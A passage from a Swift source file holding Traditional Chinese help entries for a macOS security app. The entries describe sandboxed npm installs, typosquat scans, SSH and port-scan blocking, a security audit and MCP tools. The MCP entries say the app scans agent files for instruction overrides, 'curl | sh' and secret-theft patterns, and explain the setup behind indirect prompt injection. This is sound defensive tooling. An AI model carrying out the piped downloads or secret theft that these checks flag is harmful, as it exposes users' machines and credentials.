                • 啟用方法: 在「📦 軟體包CVE比對」→「沙箱安裝 (npm/pnpm) (Pro)」分頁點選「安裝」按鈕,即可將命令列包裝器 `roamswitch-npm` 放置到 ~/Library/Application Support/RoamSwitch/bin/。
                • 兩階段流程: ①下載階段照常連網執行 `npm install --ignore-scripts` / `pnpm install --ignore-scripts`。②腳本執行階段在設有 `(deny network-outbound)` 的 sandbox-exec 設定檔下執行 `npm rebuild` / `pnpm rebuild`(若根目錄宣告了 prepare,還會執行 `run prepare`)。
                • 沙箱方式: Linux 版採用 bwrap 進行檔案系統限制,但 macOS 沒有同等技術,因此改為採用已在實機驗證可行的網路阻斷(`(allow default)` + `(deny network-outbound)`)。不限制檔案讀寫與子行程的啟動。
                • Shell 別名: 可在 shell 設定檔中追加兩行別名,讓 `npm`/`pnpm` 經由包裝器執行(選用,僅追加,不變更現有內容)。
                • 預覽: 執行前可列出專案資料夾的生命週期腳本清單(與「安裝指令碼清單」功能使用相同的掃描器)。
                • 若 sandbox-exec 不可用或執行失敗,絕不會默默回退到不加沙箱的執行。不支援 yarn。沒有 GTK/MCP 工具——這是一個從終端機使用的命令列工具。
                """,
                recommendation: "對於包含陌生套件的專案,或從外部來源取得的專案,建議使用 `roamswitch-npm install` 取代常規的 npm/pnpm install。"
            ),
            LocalizedEntry(
                id: "feat_typosquat_guard",
                title: "打字仿冒偵測 (npm/pnpm package.json, Pro)",
                summary: "將 package.json 的相依名稱與知名 npm 套件名稱清單進行編輯距離(Levenshtein 1~2)比對，偵測 expres→express、loadash→lodash 這類可能的打字仿冒。應用程式本身完全不為此進行網路連線。僅限 Pro 版。",
                details: """
                • 範圍：僅限專案自身 package.json 的 dependencies/devDependencies/optionalDependencies（peerDependencies 不在範圍內）。node_modules（已安裝的傳遞相依性）也刻意不在範圍內——打字錯誤產生於人類將相依性加入 package.json 的那一刻。
                • 比對邏輯：標準的 Levenshtein 距離動態規劃實作，將每個相依名稱與知名 npm 套件名稱清單比對。帶作用域的套件（`@scope/pkg`）以其基礎名稱（`pkg`）比較。長度差超過 2 的候選會被低成本預過濾跳過。閾值為：知名名稱長度 8 個字元以上時允許距離最多為 2，更短則僅允許距離 1。
                • 去掉 js 後綴的比對：名稱以 `js` 或 `.js` 結尾的相依名稱（nodemonjs、zustand.js 等），也會在去掉該後綴後，與去掉後綴的知名套件名稱比對（加上後綴會使直接的編輯距離超過門檻）。只有被檢查的名稱需要帶後綴：真正的 `chart` 或 `core` 不會被視為 `chart.js` 或 `core-js` 的仿冒名稱。以 `-js`、`_js` 結尾的名稱（postcss-js 等）不在這第二次比對的範圍內。
                • 清單保持更新的方式：用於比對的熱門套件名稱清單由 `PackageCveMapUpdater` 透過與 CVE 對應表相同的約每週一次、僅接收、Ed25519 簽章驗證的清單進行分發（建置時內嵌種子加兩層覆蓋，優先採用 `mapVersion` 較新的一方）。無需等待應用程式發布即可更新該清單。
                • 這是參考資訊，並非定論——已知的許可清單會部分排除一些正規的相似套件（如 preact），但並不完整。
                • 開啟方式：「📦 軟體包CVE比對」→「打字仿冒偵測 (Pro)」分頁，針對與「相依性」分頁相同的專案資料夾。MCP：`run_typosquat_scan`（`watchedFolders` 參數，僅限 Pro）。
                • 自動檢查(Pro,預設開啟):即使不使用視窗或 MCP,也會在已登記專案資料夾中的 package.json、鎖定檔或 node_modules/.package-lock.json 變更並安靜下來後、啟動後不久以及每天一次,自動檢查安裝時執行的程式碼是否增加,以及相依套件名稱是否與知名套件相似,並發出通知(不連網,也不執行任何內容)。沒有已確認狀態的資料夾不會比較,只會提示一次「請確認並記錄」。只有人可以將狀態標記為已確認,自動檢查不會更動該記錄。可透過選單項目關閉。
                """,
                recommendation: "請對任何標記 ⚠️ 的相依性逐一核實是否確實是拼寫錯誤——尤其要留意陌生的套件名稱。"
            ),
            LocalizedEntry(
                id: "feat_dependency_source_scan",
                title: "依賴來源檢查 (pip / npm, Pro)",
                summary: "讀取專案檔案，尋找會造成依賴混淆（同名公開套件取代私有套件）的設定：pip 的 extra-index-url，以及來自私有登錄庫但沒有被 .npmrc 固定的 npm 範圍。",
                details: """
                • 回報內容：①`pip_extra_index_url`——requirements*.txt、pip.conf、pyproject.toml 或 uv.toml 中的 `--extra-index-url` / `extra-index-url` 行。pip 會同時查詢該來源與 PyPI 並選取最高版本，因此同名且版本更高的公開套件會被選中。②`npm_scope_not_pinned`——npm 鎖定檔（package-lock.json、npm-shrinkwrap.json、yarn.lock v1、pnpm-lock.yaml）從 npmjs.org 以外的登錄庫安裝某個 @範圍 的套件，而專案內、直到已登錄資料夾的上層資料夾或家目錄中的任何 .npmrc 都沒有以 `@範圍:registry=` 指定它。
                • 不做的事：不會向登錄庫查詢名稱能否被搶註，不傳送任何網路請求，也不執行任何內容。結果是對設定的警告，不是攻擊成立的證據；即使這些名稱只存在於私有來源，也會列出。URL 中的憑證會被捨棄，只顯示主機名稱。
                • 不在範圍內：來自私有登錄庫的無範圍 npm 套件（.npmrc 無法固定）、yarn Berry 鎖定檔（不記錄來源）、Poetry 的 source、uv 的 `[[tool.uv.index]]`，以及非 http(s) 的索引 URL。
                • 開啟方式：「📦 軟體包CVE比對」→「依賴來源 (Pro)」分頁，針對與「相依性」分頁相同的專案資料夾。MCP：`run_dependency_source_scan`（`watchedFolders` 參數，僅限 Pro）。
                """,
                recommendation: "pip 建議用 `--index-url` 指定一個鏡像 PyPI 的私有索引，而不是 `--extra-index-url`。npm 請為每個私有範圍在專案的 .npmrc 中加入 `@範圍:registry=<你的登錄庫>`。"
            ),
            LocalizedEntry(
                id: "feat_port_scan_guard",
                title: "入站連接埠掃描偵測 (自動封鎖, Pro)",
                summary: "偵測在短時間(5分鐘)內連線至多個不同連接埠(15個以上)的來源IP並發出通知(這是nmap/masscan等偵察工具的典型特徵)。偵測到的掃描來源預設會被自動封鎖10分鐘。僅限 Pro。",
                details: """
                • 運作方式：具有特權的Helper透過`tcpdump -i pflog0`監控pf(封包過濾器)日誌，偵測在短時間視窗內到達足夠多不同目的連接埠的來源IP。判定僅根據日誌記錄，絕不會變更或檢查通訊內容本身。對應Linux版的`port_scan_detect.rs`(nftables `log` + `journalctl`)。
                • 自動封鎖：偵測到的掃描來源會透過`PFRulesetCoordinator`加入pf規則，預設封鎖10分鐘。自動封鎖可狜立於偵測功能本身單狜開關。
                • 通知：每次偵測(及封鎖)都會發送macOS通知，並記錄到統一的事件時間軸中。
                • 開啟方式：選單列 → 「連接埠與裝置監控」 → 「🔍 入站連接埠掃描偵測 (Pro)」。開啟與關閉都會先跳出確認對話框。啟用 Pro 時會自動開啟（您手動關閉的選擇會被保留）。特權輔助工具尚未核准時不會發生任何事，核准後會自動開始。僅自動封鎖可在同一選單中透過「自動封鎖入站連接埠掃描來源 (10分鐘)」單獨關閉。
                """,
                recommendation: "沒有依IP的許可清單，封鎖會在10分鐘後自動解除。如果您在家庭或公司環境中定期執行合法的掃描工具(資產盤點、弱點掃描等)，建議在其執行期間關閉自動封鎖(僅保留偵測/通知)，以避免因誤判而反復封鎖。"
            ),
            LocalizedEntry(
                id: "feat_ssh_guard",
                title: "SSH 暴力破解偵測與封鎖 (Pro)",
                summary: "僅在遠端登入（SSH）開啟時讀取 sshd 日誌，偵測在短時間內多次登入失敗的來源並通知您。預設會在 1 小時內封鎖該來源對 SSH 的新連線（每次重複變為 4 倍，上限 7 天）。僅限 Pro。",
                details: """
                • 運作方式：特權輔助程式透過 `log stream`（統一日誌）讀取 sshd 的日誌行。遠端登入關閉的 Mac 不會讀取任何內容（每分鐘只檢查一次服務是否已載入）。日誌行中的使用者名稱由攻擊者決定，因此特權輔助程式本身不解析這些行，而是交給降低了權限的獨立行程解析。來源位址從行的末尾（sshd 自己寫入的部分）讀取，因此在使用者名稱裡寫入假位址也無法讓第三方被封鎖。`logger -t sshd` 等非 sshd 寫入的行會被忽略。
                • 計入的失敗：`Failed password`、`Invalid user`、驗證前中斷、`maximum authentication attempts exceeded`。同一次嘗試會出現在多行裡，不會重複計數；`Failed publickey` 不計入。預設 10 分鐘內 6 次。IPv6 以 /64 合併計數。
                • 封鎖：透過 pf 規則，僅丟棄對 SSH 連接埠（22 以及 sshd_config 的 Port）的新連線（SYN）。已建立的工作階段不會被中斷。閘道、DNS 和本 Mac 本身的位址不會被封鎖。它與連接埠掃描封鎖、VPN 終止開關和連接埠封鎖分開管理，互不破壞。不會啟動網路隔離（Air-Gap）。到期的解除由每分鐘一次的清理完成，因此最多會延遲約 1 分鐘。
                • 排除：排除清單（IP/CIDR）中的來源、目前正透過 SSH 連線的來源、30 天內透過公鑰登入成功的來源不會被封鎖。在執行著 fail2ban、sshguard 或 DenyHosts 的 Mac 上，封鎖交給它們，只做偵測和通知。
                • 通知：僅在封鎖時，以及多次失敗的來源登入成功時（嚴重等級，不會中斷工作階段）依來源彙整通知。單次失敗不會觸發通知。登入（Accepted）會連同來源、帳號、驗證方式和金鑰指紋一起記錄（最近 200 筆），也用作重要系統檔案竄改通知的線索。ATT&CK：T1110。
                • 開啟方式：選單列的「連接埠與裝置監控」→「🔑 SSH 暴力破解偵測與封鎖 (Pro)」。條件、排除清單以及被封鎖來源的清單（可解除）在「SSH 暴力破解封鎖設定…」中。啟用 Pro 時自動開啟（自行關閉的選擇會被保留）。MCP：`get_ssh_guard_incidents`（唯讀）。
                • 限制 SSH 來源（Pro，預設關閉）：在「SSH 暴力破解封鎖設定…」的「限制 SSH 來源」中填入允許的 IP 位址或範圍（IPv4/IPv6，可用 CIDR，最多 64 行）並啟用後，pf 會拒絕不在清單中的來源發往 SSH 連接埠的新連線（SYN）。已建立的連線不會被中斷。這台 Mac 本身與迴路位址即使不寫也允許。清單為空，或目前已登入的來源不在清單中時，特權輔助程式會拒絕啟用（不信任 App 端的檢查）。規則未能載入 pf 時，不會顯示為已啟用。透過 VPN（如 Tailscale）的連線依來源位址判斷，請填入需要的範圍（Tailscale 為 100.64.0.0/10）。輔助程式重新啟動與系統重新開機後狀態會恢復，在 sshd_config 新增 Port 後一分鐘內會跟隨。不會新增放行（pass）規則，因此不會穿過 VPN 緊急斷網開關。它與暴力破解封鎖是各自獨立的規則，互不影響。Pro 到期後不會自動移除，可隨時透過「取消限制」自行解除。
                """,
                recommendation: "如果外出時自己的來源位址會變，請先用公鑰登入一次，或把該範圍寫進排除清單，以免被誤封。若已被封鎖，可在設定視窗的清單中解除。停用密碼驗證、只用公鑰驗證，暴力破解就失去了意義。"
            ),
            LocalizedEntry(
                id: "feat_sensor_pairing",
                title: "RoamSwitch Sensor 配對 (配對碼方式, Pro)",
                summary: "管理與同一區域網路上的獨立產品「RoamSwitch Sensor」(專用主動稽核集線器)之間的相互信任配對。採用由 Sensor 核發配對碼的主動配對方式，假定 Sensor 以固定 IP 運作，因此不再使用 mDNS 自動探索。僅限 Pro。",
                details: """
                • 運作方式：產生並永久保存此裝置自身的 Ed25519 金鑰對。配對時，此裝置攜帶 Sensor 操作者核發的一次性配對碼(核發後 10 分鐘失效)以及此裝置自身的位址/主機名稱，連線至 Sensor 的 TCP 監聽器(連接埠 50543)。若配對碼有效，Sensor 會將此裝置的公開金鑰加入其信任清單。
                • 請求稽核：配對完成後，可透過「向 Sensor 請求稽核」要求 Sensor 執行一次主動稽核(可達性驗證)。由於 Sensor 是非同步產生結果，此裝置端常駐的特權輔助程序會每隔 5 分鐘自動嘗試取得結果，最多 5 次。取得的結果也會保存在此裝置上，可於設定畫面的「稽核結果」清單中查看。
                • 開啟方式：選單列 → 「連接埠與裝置監控」 → 「🔍 RoamSwitch Sensor 配對…」。顯示此裝置自身的公開金鑰/位址(附複製按鈕)、已配對的 Sensor 清單(取消配對按鈕)、配對碼輸入表單以及稽核結果清單。
                • 使用與 Linux 版(`roamswitch-core::sensor_pairing`)相同的 TCP 控制協定——連接埠 50543、換行分隔 JSON、Ed25519 簽章。
                • 通訊保護（TLS）：控制 API 透過 TLS 1.3 連線，Sensor 憑證僅透過固定其指紋（憑證的 SHA-256）來信任（不驗證 CA 與主機名稱）。配對時需手動輸入 Sensor 螢幕上顯示的指紋（絕不透過網路自動取得）。配對請求透過簽章與該指紋及本裝置的金鑰綁定，因此使用其他憑證的中間人會失敗。若 Sensor 重新產生憑證（tls rotate），連線會被拒絕，需要以 Sensor 螢幕上的新值透過「登錄／更新指紋」重新固定（絕不自動更新）。在指紋固定功能出現之前配對的舊 Sensor 仍使用明文通訊（視窗中會顯示警告）；TLS 失敗時不會自動退回明文。
                """,
                recommendation: "請僅使用確實由您自己設定的 RoamSwitch Sensor 操作畫面所核發的配對碼。如果被要求輸入陌生的配對碼，請勿配對——建議向網路管理員核實。"
            ),
            LocalizedEntry(
                id: "feat_security_health_checker",
                title: "Mac 安全稽核（分數與修正步驟）",
                summary: "檢查系統強化、網路防禦、驗證與存取控制、連接埠曝露、惡意軟體防護、實體裝置防護等方面，並顯示 0 到 100 分的分數、等級，以及每個未通過項目的修正步驟。免費版即可使用。",
                details: """
                • 系統強化：1. FileVault、2. SIP（系統完整性保護）、3. Gatekeeper、4. 自動安全更新、5. Apple XProtect、6. 備份（Time Machine 最近一次備份在 7 天內；不檢查能否還原）。
                • 網路防禦：7. macOS 防火牆、8. 隱形模式、9. Wi-Fi 加密強度、10. ARP 詐騙監控、11. 閘道 ARP 固定、12. 代理伺服器自動探索 (WPAD / PAC)。
                • 驗證與存取控制：13. SSH 遠端登入設定（是否停用 root 登入、僅限金鑰驗證）、14. sudo 權限提升（`NOPASSWD` 稽核）、15. AI 代理程式憑證檔案。
                • 服務與連接埠曝露：16. 公開連接埠。
                • 惡意軟體與下載保護：17. 網頁與郵件保護、18. DNS 威脅防護、19. 釣魚與惡意連結保護（Safari 詐騙網站警告）。
                • 實體連接埠與裝置：20. 非法 USB / BadUSB 實體連接埠防護、21. macOS 配件連線保護。
                • 不適用項目：受信任網路上的防火牆與隱形模式、遠端登入關閉時的 SSH 檢查，以及輔助工具連線前的 sudo 稽核，都會排除在分數計算之外。
                • 22. 新增的受信任憑證（憑證授權單位）（`trust_anchors`，網路防禦）：針對使用者網域與管理員網域讀取 `security dump-trust-settings`。只有當人、管理員或描述檔設定過時，憑證才會帶有信任設定，所以列出的憑證都是有人新增的；Apple 自帶的根憑證不計入，信任結果為「deny」（不信任）的憑證也不計入。如果新增憑證的名稱看起來像攔截工具（mitm、proxy、charles、fiddler、burp、portswigger、zscaler、netskope、squid、inspection、sslsplit），該項不合格並列出名稱（最多 3 個）。其他新增憑證（公司根憑證、mkcert 等）作為資訊顯示，該項合格（若是你自己設定的就沒有問題）。無法讀取該指令時，該項為「無法確認」。原因：讀取加密通訊（包括密碼與 API 金鑰）的代理，需要 Mac 信任它的憑證授權單位。看不到的內容：應用程式自帶的憑證，以及憑證是何時新增的；新增的憑證出現時也不會通知。偵測涵蓋：T1553.004（部分）。不會變更任何內容，也不會傳送任何內容。
                • 23. 容易被利用的弱點 (已安裝的軟體)（`package_cve_exposure`，系統強化）：檢查 Homebrew 套件與 PHP。將透過 `brew list --versions` 讀取的 Homebrew 套件，與更新程式下發的已簽章已知 CVE 資料（Homebrew 用）以及每天下發的 CISA KEV 清單比對。若 CISA 確認已被利用（KEV）的弱點，或 EPSS 達 90% 以上的弱點，仍留在受影響的版本中，則判為不合格，並顯示套件名稱與 CVE 編號（狀態欄最多 3 個）。風險接受尚未到期的項目不計入。對於 PHP，讀取 Homebrew、MAMP、Herd 與 PATH 中執行檔的版本，以及 php.ini、FPM 與 Apache 的設定。版本早於修補版本（兩個嚴重弱點 CVE-2026-109618 與 CVE-2026-109619，修補版本為 8.2.35、8.3.36、8.4.27、8.5.12；8.1 及更早版本沒有修補版本），或符合 CVE-2026-115560 的條件（設定為 php_binary 或 php_serialize、應用程式碼以 ini_set() 切換、upload_progress 已啟用，三者同時具備；目前沒有修補版本）時判為不合格。mod_php 或啟用 upload_progress 等中等以下的提示不會判為不合格。資料中收錄的 Homebrew php 依資料計算，不會重複計算。PHP 執行檔僅在顯示版本時啟動。不進行網路通訊。結果保留 30 分鐘，20 秒內未完成則顯示「無法確認」。沒有 Homebrew 套件也沒有 PHP 時判為不適用，不計入分數。沒有資料時同樣顯示「無法確認」。看不到的內容包括：非 Homebrew 安裝的 PHP 以外的軟體、資料中沒有對應項目的弱點，以及在最新 KEV 清單之後才列入 KEV 的 CVE（詳細欄會顯示資料版本與 KEV 日期）。PHP 的工作階段檔案由 Web shell 偵測規則的掃描讀取，不在本項目中。狀態欄會顯示已安裝套件中資料收錄的數量。
                • 24. 透過 Tailscale 的曝露（`overlay_exposure`，網路防禦）：這台 Mac 加入 tailnet 時，檢查 tailnet 一側能看到什麼。在沒有開啟 Tailscale 入站封鎖（shields up）的情況下，如果有 SSH、檔案共享、遠端控制、資料庫、無驗證的 AI 推論伺服器等高風險連接埠在 tailnet 可達的位置監聽，則不合格。只計算綁定在萬用位址或 tailnet 位址（100.64.0.0/10、fd7a:115c:a1e0::/48）上的監聽，只綁定在區域網路位址或迴路位址上的監聽不計入。ngrok 或 cloudflared 與 Tailscale 同時執行時也不合格（依可執行檔名稱判斷）。作為 Exit Node 或 Subnet 路由對外通告，以及 Tailscale SSH，只顯示狀態，不算不合格。讀取的內容是 `tailscale status --json`（只看是否在執行）、`tailscale debug prefs`（只取 ShieldsUp、AdvertiseRoutes、RunSSH 三項，其餘丟棄，不記錄金鑰等）、監聽連接埠清單和正在執行的程式名稱。不向外部傳送任何內容，也不變更任何設定。找不到 Tailscale 或它沒有執行時，該項不適用，不計入分數。當高風險連接埠可達且入站攔截未開啟時，還會讀取 `tailscale debug netmap`（讀取 PacketFilter，即此裝置收到的 ACL 規則，以及 Peers（這台 Mac 可見的裝置）的數量；Peers 只數個數，不讀取內容；輸出中的金鑰等會被丟棄，也不記錄任何內容）。被這些規則限定為特定單一裝置的連接埠會顯示為「N 個來源」，不再指出；沒有任何規則允許的連接埠同樣不指出。但來源數達到這台 Mac 可見裝置的 9 成以上（可見裝置至少 5 台）時，視為幾乎整個 tailnet 都能連入，仍會指出該連接埠，並顯示「幾乎整個 tailnet 都可連入」。這絕不表示 ACL 正確。無法確定地讀取規則時（命令不被允許或失敗、輸出不是預期的 JSON、規則使用萬用字元、範圍或能力），判定與沒有 ACL 時相同，連接埠仍會被指出。不會因為有 macOS 防火牆就判為合格。要封鎖入站連線，請執行 `sudo tailscale set --shields-up`（這台 Mac 連向其他裝置的連線不受影響）。
                • 25. SNMP 曝露（`snmp_exposure`，連接埠曝露）：讀取 macOS 內建的 SNMP 服務（snmpd）的設定。在 /etc/snmp/snmpd.conf 以及 snmpd.conf.d、snmpd.d 中的 *.conf 裡，如果有一行仍使用 SNMP 的預設社群名稱，且沒有限制來源和 OID（rocommunity、rwcommunity，或來源為 default 的 com2sec），則不合格。snmpd 正在監聽（UDP 161 綁定在非迴路位址）時，警告說明其他裝置現在就能讀取資訊；已停止時，警告說明一旦啟用就會如此。預設設定只限定了一個 OID，所以合格，且 snmpd 出廠時是停用的。僅在監聽但設定沒有問題（例如只用 SNMPv3）時，不判為不合格。只讀取設定檔和 `netstat -an -p udp` 的輸出，不會啟動 snmpd，也不會對外傳送任何通訊。社群名稱不會顯示也不會記錄。snmpd.conf 裡的 include 行不會被跟隨。
                • 26. 受信任網路的識別(連線記錄)(`trusted_network_identity`，網路防禦)：檢查目前連線的已登記網路在登記時是否同時記錄了連線的加密類型(Open、WPA2 等)。沒有記錄的舊登記僅憑閘道 MAC 被信任，無法察覺冒用相同 MAC、加密較弱的偽造網路，因此不合格。未連線已登記網路時不適用，也不計入分數。在選單的「已註冊網路」中選擇「在目前網路上重新登記,以記錄連線」即可修正(名稱和防護等級不變)。只讀取本機上的登記清單和已知的閘道 MAC，不會對外傳送任何通訊。
                • 27. 容器映像檢查的 Alpine 資料（`container_image_map`，系統強化）：檢查 MCP 工具 `run_container_image_scan` 用來比對 Alpine 映像的帶簽章 Alpine 資料是否已安裝。資料由應用程式每週安裝一次。未安裝期間，對 Alpine 映像的回答是「未檢查」(`no_map`)，不能理解為「沒有發現問題」。未安裝 docker 時不適用，也不計入分數。只讀取一個本機檔案，不向網路傳送任何內容，也不執行映像檢查。
                • 等級：100 分為 S、85 至 99 分為 A、70 至 84 分為 B、低於 70 分為 C。也可透過 MCP 工具 `get_security_report` 取得。
                • 分數與預設：分數以「最高安全」預設為理想狀態來計算。由設定預設切換的防護，開啟時計為通過，關閉時計為未通過。已由現有項目檢查的防護不會重複計算。需要 Pro 或前提條件未滿足的防護不適用。「與預設的差距」一項(`preset_gap`)不計入分數，它列出目前所選預設與「最高安全」之間的差異。較輕的預設分數較低，是正確的行為。
                • 保護的運作狀態：依防護項目（36 項）列出已開啟的保護是否真正在運作的視窗。可從選單（Mac 安全綜合診斷 > 🛡️ 保護的運作狀態…）開啟，也可用綜合診斷報告頂端卡片（摘要和未運作的保護）上的「顯示所有保護…」開啟。狀態共五種：已生效、部分生效、未生效、關閉、僅限 Pro。未運作的保護會顯示原因代碼（如 `pro_not_active`、`helper_not_connected`、`system_extension_not_approved`）以及說明原因與解決方法的句子；依原因，還會出現「認證 Pro 版…」「批准輔助工具…」「開啟系統設定…」按鈕。每 15 秒以及按下「重新確認」時重新讀取。在沒有 Pro 的 Mac 上，僅因預設值而開啟的 Pro 功能顯示為「僅限 Pro」，不計為故障。有保護未運作時，選單頂端還會出現一行「⚠️ 有保護未生效(N 項)。查看原因…」。判定使用與選單標記、通知和 MCP 的 `get_guard_status` 相同的資料。偵測資料的更新停止時（`state_stale`）不發通知，只顯示在選單和這個視窗中。 每一行都會說明這項保護監看什麼（作用）以及它在選單的哪裡（位置）。沒有運作的行還會顯示原因、對偵測的影響、狀況（哪個輸入停了、重新啟動的次數和時間、無法讀取的檔案名稱及原因）、帶編號的步驟和可以按下的按鈕（開啟「完全取用磁碟」設定、重新啟動此項保護、開啟此功能等）。選單提示和通知也以同樣的句子開頭（名稱、作用、輸入、原因、影響）。`get_guard_status` 的 readers 中包含最近一次掃描無法讀取的範例（skippedSamples：路徑和原因，最多 5 個）。
                • 設定被削弱時的通知（預設開啟）：診斷之後，上次合格（或不適用）而現在不合格的設定，用一則通知告知。涵蓋 10 項不會自行變化的設定（SSH、sudo、SIP、Gatekeeper、自動更新、XProtect、瀏覽器的釣魚防護、配件連線保護、FileVault、備份新舊）。Wi-Fi、ARP、開放連接埠這類隨時變化的內容，以及結果取決於所連網路的防火牆項目不在其內。無法測量的項目不計入。第一次診斷只做記錄，同一項目 24 小時內不重複，通知關閉期間發生的削弱在重新開啟後也不會通知。不會傳送任何資料。可用選單中的「設定被削弱時通知」關閉，狀態顯示在 `get_guard_status` 的 configRegressionNotice 中。Linux 版有相同功能（由常駐程式在每小時的檢查之後執行，不區分 Pro）。
                • 保護已停止或變弱的通知(守衛停止、輔助程式或 Endpoint Security 延伸功能停止、讀不到保護狀態、共享服務開關切換失敗、Tailscale 出口節點離線或路徑未受保護):和 Pro 一樣,也發給 Free(橫幅和通知歷史)。相同的文字 10 分鐘內不重複,維護時段內保持安靜。偵測通知不變。
                • 瀏覽器擴充功能權限檢查(選單中的「🧩 檢查瀏覽器擴充功能的權限…」): 讀取 Chromium 系瀏覽器擴充功能的 manifest.json,依權限的組合分級。debugger 為高;所有網站的存取權限加上 webRequest、cookies、tabs 或 scripting 為中;nativeMessaging、proxy、management,以及之後才請求的強權限為資訊。以開發人員模式載入的擴充功能,或從商店以外更新的擴充功能,會附上註記而不是分級。相對於您標記為已確認的狀態,出現新擴充功能或權限增加時會自動通知(通知為 Pro;僅通知,不會停止任何東西)。不進行網路通訊,清單只保留在這台 Mac 內。不讀取 Firefox。
                """,
                recommendation: "定期開啟稽核報告，依照顯示的修正步驟處理標示 ⚠️ 的項目，並維持在 A 級以上。"
            ),
            LocalizedEntry(
                id: "feat_autonomous_sentinel",
                title: "背景自主巡邏、ClamAV 病毒特徵庫更新與排程掃描",
                summary: "每 4 小時在背景重新整理安全稽核、連接埠、USB 裝置與 XProtect 狀態（所有版本皆適用）。Pro 版另會警告分數下降、自動更新 ClamAV 特徵庫，並每天執行一次病毒掃描。",
                details: """
                • 定期稽核（所有版本）：啟動後約 30 秒開始，之後每 4 小時執行一次，即使長時間停留在同一個網路，結果也能保持最新。
                • 分數下降警告（Pro）：當分數低於 80 或有 4 個以上項目未通過時通知您。
                • ClamAV 特徵庫（Pro）：靜默執行 `freshclam`。
                • 排程掃描（Pro）：每天一次，以 ClamAV 掃描 `~/Downloads`、`~/Desktop` 與 `~/Library/LaunchAgents`。發現威脅會自動隔離並發出緊急警示；結果乾淨時只會顯示安靜的完成通知。若只發現 EICAR 測試特徵碼，不會顯示任何內容，僅記錄於通知歷史。
                """,
                recommendation: "使用 Pro 版時建議安裝 ClamAV，讓特徵庫更新與排程掃描能自動執行。"
            ),
            LocalizedEntry(
                id: "feat_simulation_self_test",
                title: "模擬（自我測試）工具",
                summary: "在不造成任何真實攻擊或檔案損壞的情況下，安全地測試勒索軟體防禦、惡意軟體偵測氣隙，以及 Docker 風險偵測是否正常運作。",
                details: """
                • 位置：位於「惡意軟體防護 (XProtect & ClamAV)」的底部。
                • 🚨 勒索軟體防禦模擬測試（驗證運作）…：執行與偵測到加密行為相同的步驟，檢查氣隙與緊急視窗是否正常運作。不會傷害任何檔案。
                • 🚨 惡意軟體偵測聯動 Air-Gap 模擬（功能測試）…：執行與真實 XProtect 偵測相同的步驟，檢查圍堵與緊急視窗的運作。事件會被標記為模擬。
                • ⚠️ Docker 風險偵測模擬（驗證運作）…：檢查特權容器通知是否會送達，不會實際觸碰 Docker。
                • 注意：氣隙測試會真的暫時斷網。請從緊急視窗解除（模擬測試視為高可信度，不會在 10 分鐘後自動解除，最長 1 小時後轉入降級模式）。
                • 若要測試下載保護，可使用無害的 EICAR 測試檔（不會出現橫幅，會記錄於通知歷史）。
                """,
                recommendation: "在啟用 Pro 或變更設定後執行一次模擬，確認通知與氣隙按預期運作。"
            ),
            LocalizedEntry(
                id: "feat_privileged_helper",
                title: "特權輔助工具（RoamSwitchHelper，XPC）",
                summary: "只有需要 root 權限的操作（PF 防火牆、共享服務、DNS、氣隙等）會由特權分離的 LaunchDaemon 輔助工具透過 XPC 執行。",
                details: """
                • 特權分離：主應用程式以一般使用者權限執行，僅將 pf 規則變更、共享常駐程式控制、DNS 設定、ARP 固定、重要檔案雜湊計算等交由 `RoamSwitchHelper` 處理。
                • 註冊方式：透過 macOS 的 SMAppService 以應用程式內建的 LaunchDaemon 形式註冊。首次使用需要在「系統設定」→「一般」→「登入項目與延伸功能」中核准。若應用程式不在「應用程式」資料夾中，則無法註冊（faq_install_location）。
                • 附屬常駐程式：也會註冊用於氣隙保護機制（低可信度 10 分鐘後自動解除，高可信度達上限後轉入降級模式）與開機閘（最多 90 秒）的輔助 LaunchDaemon。
                • 驗證機制：XPC 連線時會檢查程式碼簽署（Team ID），拒絕來自未經授權程序的呼叫。
                • 更新後的重新核准：應用程式會自動嘗試切換為新版輔助工具，但 macOS 有時仍會將其設為待核准狀態。此時選單列圖示會變為警告樣式，顯示「⚠️ 更新後需要重新核准」，並會同時發出通知提醒。
                • 儲存狀態檔案：輔助程式和 App 儲存的狀態檔案，先寫入同一資料夾中的暫存檔，寫入磁碟後再替換檔名。儲存位置是符號連結時不寫入。像 App 和 MCP 伺服器這樣由多個處理程序更新的檔案，會先加鎖再讀寫。同一個鍵出現兩次的 JSON 視為已損壞，不當作空記錄。
                """,
                recommendation: "首次啟動時出現提示，請核准輔助工具。若尚未核准，選單會顯示「⚠️ 批准輔助工具…」。更新後若出現此提示或通知，同樣可透過「系統設定」>「一般」>「登入項目與擴充功能」重新核准。"
            ),
            LocalizedEntry(
                id: "feat_mcp_server",
                title: "MCP 伺服器整合（供 AI 助理使用的存取）",
                summary: "RoamSwitch.app 內建 MCP（Model Context Protocol）伺服器，讓 Claude 等 AI 助理可以查詢您 Mac 的安全狀態。沒有任何工具會變更設定、保護等級、連接埠或裝置。只有三個工具會寫入內容，而且只寫入各自的記錄檔。",
                details: """
                • 傳輸方式：僅限本機 stdio。執行檔位置：`/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`。
                • 主要工具（共 43 個）：`get_security_report`（安全稽核）、`verify_security_findings`（重新確認稽核所指出的問題是否仍然存在，唯讀；以 `change` 區分是已修復還是原本就不適用）、`get_exposed_ports`、`get_guard_status`、`audit_url_safety`、`audit_secrets`、`audit_mcp_configs`（檢查 MCP 用戶端設定檔中的危險項目（包括讀取他人撰寫文字的伺服器與可執行指令或向外傳送資料的伺服器同處一份設定，即間接提示注入的前提）；本機、唯讀；也可在「惡意軟體防護」→「🧩 稽核 MCP 設定（AI 整合）…」的專用視窗中執行）、`audit_agent_setup`（檢查提供給 AI 代理的指示檔、技能和 OpenClaw 設定中的危險內容，如不可見的 Unicode 字元、指示覆蓋、curl | sh、竊取機密的形態；也以同樣的規則檢查代理的記憶，並檢查已登記專案中的 `.vscode/tasks.json`（開啟資料夾時自動執行的工作）和 `.github/workflows`（帶機密執行 Pull Request 的程式碼、把不可信文字放進指令碼、未固定到提交的第三方 Action）；對 Claude Code 的設定（`~/.claude` 以及各已登記專案 `.claude` 資料夾中的 `settings.json` 和 `settings.local.json`），還會檢查不經確認就執行一切的權限模式、允許任意指令的過寬許可規則、掛鉤和被更改的 API 連線點，並指出標記為已確認之後變寬鬆的設定（刪除了禁止規則、增加了寬泛的許可規則或掛鉤、提高了權限模式、關閉了沙盒）；規則和指令的文字不會出現在結果中；本機、唯讀；也可在「惡意軟體防護」→「🤖 稽核 AI 代理的指示檔…」視窗中執行）、`audit_security_logs`、`get_quarantine_status`、`get_notification_history`、`get_canary_status`、`get_port_anomaly_incidents`、`get_ssh_guard_incidents`（SSH 